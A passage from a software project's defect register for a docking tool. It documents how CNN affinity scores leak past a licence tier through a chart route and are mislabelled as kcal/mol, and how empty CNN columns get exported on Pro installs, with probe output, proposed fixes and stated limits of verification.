| Academic cannot produce the input | `SCREENING_COLUMNS` matches `cnn` **0** times (control: it matches `best_affinity` once), and both `run_gnina_docking` and `virtual_screening_gnina` open with `get_tier_manager().require_pro("GNINA AI rescoring")` followed by `require_gnina_available()` — licence first, binary second |
| An **empty** CNN column cannot trip it | `_has_values` ends in `pd.to_numeric(...).notna().any()`, so a column of blanks is not "has CNN" |
| The panel applies no tier of its own | `grep -cie 'isProPlus\|tierHint\|capabilit'` over `ResultsOverviewPanel.tsx` returns **0** |

**Reproduced on both tiers, same fixture, so each probe has a red control.** A screening CSV
with `scoring_engine=gnina`, `best_affinity=-8.4/-7.1`, `best_cnn_affinity=7.42/6.15`;
Academic via `DOCKING_PRO_FORCE_DOWNGRADE=1`, Pro via `DOCKING_PRO_TIER=pro` plus the
in-process Ed25519 issuer `tests/license_test_keys.arm_development_issuer()` — a real
verified key, not an env grant, which is the pattern `tests/conftest.py` uses. Running the
route's own chart-series lines:

```
[PRO]  EGFR: score_col='best_cnn_affinity'  label='CNN affinity (pK)'  higher_is_better=True
[PRO]  EGFR: series = [{'ligand':'LIG_A','score':7.42},{'ligand':'LIG_B','score':6.15}]
[ACAD] EGFR: score_col='best_cnn_affinity'  label='CNN affinity (pK)'  higher_is_better=True
[ACAD] EGFR: series = [{'ligand':'LIG_A','score':7.42},{'ligand':'LIG_B','score':6.15}]
```

and the long table:

```
[ACAD] columns: ['Ligand','Target','Best_Affinity_kcal_mol','run_id','scoring_engine']
[ACAD] rows:    [{'Ligand':'LIG_A','Target':'EGFR','Best_Affinity_kcal_mol':7.42, ...}]
```

**The `kcal/mol` half is the more serious one, and it is not tier-specific.** `7.42` is a
predicted pK. Under a heading that says kcal/mol a positive number reads as *unfavourable*,
and a reader sorting ascending — the correct direction for kcal/mol — puts the best
compound last. `export/derived_columns.py` records this exact contradiction, unit **and**
sign, as already fixed once in the Streamlit header (#108) and once in the exported schema,
with the reasoning for renaming rather than aliasing. The matrix path reintroduces it on a
different surface, and it mislabels on **Pro and Enterprise too**, where no tier gate would
ever help.

**Why this is a defect and not merely a quirk.** `licensing/tier_manager.withheld_tier_artifacts()`
returns exactly this CSV on Academic — confirmed in the run above — under a docstring
stating that such a file "is not shown, exported or re-published while the tier lacks the
feature", because "the export layer and the UI gate on the same feature flags". Six other
layers keep that promise: Academic's `scoring_engines` is `('vina',)`, `Feature.GNINA` is
Pro-only, `report_export._active_export_columns()` drops the three CNN columns (49 export
columns on Pro, 32 on Academic), `build_export_dataframe` additionally drops any raw column
whose name contains `cnn`, `api/server._redact_screening_rows` strips all four CNN keys
from the API row payload, and `_row_primary_score` re-bases the score (the same gnina row
exports `7.42` on Pro and `-8.4` on Academic). This one route makes the committed claim
false as written.

**Fix, and the trap in it.** Gating the two reads on `Feature.GNINA`, as the export layer
already does, closes the tier half. It does **not** close the `kcal/mol` half: a field named
`Best_Affinity_kcal_mol` holding whatever `primary_score_column` chose is wrong on every
tier, and the honest repair is to carry the score column's identity alongside the value —
`score_label` already exists for exactly that — rather than to name one field after one of
the two quantities it can hold. Fixing only the gate would leave the mislabel in place on
the tiers where the number is legitimate, which is where a chemist will actually read it.

**Not checked.** No end-to-end Academic run through the real API or the built React bundle:
this is the route's own code, run directly on the shipped modules, not an HTTP response.
`web/` vitest was not run, though `hitSort.test.ts`, `sizeBias.test.ts` and
`CompoundsPage.test.tsx` all touch CNN. No pytest leg and no container: a host pytest leg
is "heavy" under `CLAUDE.md` and another session held the suite lock throughout. GNINA
itself cannot run on this machine, so nothing here was confirmed against a real CNN run.

**Provenance.** Found 2026-12-29 while answering "can a CNN score, or any claim about one,
reach a user of an Academic install?". The chain was re-derived independently by a second
session, by content rather than by line number, before it was logged. Pre-existing on
`main`; no code was changed for this entry.

### R-004 — A Pro or Enterprise install exports three permanently-empty CNN columns on every Vina run

- **Status:** open, unowned. Found 2026-12-29, alongside R-003, as its red control.
- **Severity:** low-to-medium, and entirely cosmetic until somebody reads the CSV as data.
  Blank cells under `CNN_Score` and `CNN_Affinity_pK` invite the reading that the CNN ran
  and scored nothing.
- **Scope.** **Not an Academic defect** — Academic drops all three columns. This is the
  *opposite* failure to R-003: there, a licence gate was missing; here, the licence gate is
  the only gate there is.
- **Where:** `src/docking_pro/export/report_export.py` — `_active_export_columns()` and the
  `_PRO_ONLY_EXPORT_COLUMNS` set it filters with.

**What happens.** `_active_export_columns()` removes `CNN_Score`, `GNINA_Ranking_Score_pK`
and `CNN_Affinity_pK` when `Feature.GNINA` is off, and keeps them whenever it is on —
whether or not a single row holds a value. Verified with a **Vina-only** fixture:

```
[PRO-VINA] CNN/GNINA COLUMNS: ['CNN_Score','GNINA_Ranking_Score_pK','CNN_Affinity_pK']
[PRO-VINA]   values: [{'CNN_Score': None, 'GNINA_Ranking_Score_pK': None, 'CNN_Affinity_pK': None}, ...]
[ACAD-VINA] CNN/GNINA COLUMNS: []
```

Because GNINA ships only in the GPU edition, **every** Pro or Enterprise install on a
CPU-only machine exports three blank CNN columns on every run it will ever do.

**The repo already holds both halves of this.** `export/limitations.py` states the
principle, about the consensus columns: exporting them "would ship permanently-empty
columns to runs that never asked for consensus" — which is why those five are withheld.
And `export/medchem_pack.py` implements the test: its CNN column appears only when
`"CNN_Affinity_pK" in top.columns` **and** `.notna().any()`. The main export list applies
neither.

**Fix.** The same two-part condition `medchem_pack` already uses: licence **and** a value
present. Note that this means the export's column set stops being a constant per tier and
starts depending on the rows, which is the behaviour `limitations.py` describes for the
consensus columns, so the precedent is in-tree.

**Not checked.** Host-side function calls only, as for R-003; no container, no pytest leg,
no GPU edition.

**Provenance.** Found 2026-12-29 as the red control for R-003 — the probe had to be shown
able to emit CNN columns before its silence on Academic could count as evidence. Logged
rather than fixed, by the owner's decision of the same day.
